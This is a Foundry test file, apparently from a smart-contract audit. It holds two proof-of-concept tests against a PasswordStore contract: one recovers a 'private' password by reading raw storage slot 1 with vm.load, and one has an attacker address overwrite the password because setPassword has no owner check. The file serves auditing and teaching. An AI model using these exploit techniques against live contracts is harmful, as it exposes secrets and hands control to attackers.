// SPDX-License-Identifier: MIT
pragma solidity 0.8.18;

import "forge-std/Test.sol";
import "../src/PasswordStore.sol";

contract PasswordStoreAuditTest is Test {
    PasswordStore store;
    address owner = address(0xA11CE);
    address attacker = address(0xBEEF);

    function setUp() public {
        vm.prank(owner);
        store = new PasswordStore();
        vm.prank(owner);
        store.setPassword("CorrectHorseBatteryStaple");
    }

    /// @notice H-01 PoC: password stored in plain on-chain storage is publicly readable
    function test_H01_passwordIsPubliclyReadableViaStorage() public {
        // s_owner @ slot 0, s_password (string) @ slot 1
        bytes32 raw = vm.load(address(store), bytes32(uint256(1)));

        // short-string layout (Solidity): low byte = (length * 2)
        uint256 len = uint256(raw) & 0xff;
        assertEq(len % 2, 0, "should be short-string layout");
        len = len / 2;

        bytes memory out = new bytes(len);
        for (uint256 i; i < len; i++) {
            out[i] = bytes32(raw)[i];
        }
        string memory recovered = string(out);

        assertEq(recovered, "CorrectHorseBatteryStaple");
        emit log_string(recovered);
    }

    /// @notice H-02 PoC: setPassword() lacks onlyOwner — anyone can overwrite
    function test_H02_anyoneCanSetPassword() public {
        vm.prank(attacker);
        store.setPassword("HACKED_BY_ATTACKER");

        vm.prank(owner);
        string memory current = store.getPassword();
        assertEq(current, "HACKED_BY_ATTACKER");
    }
}
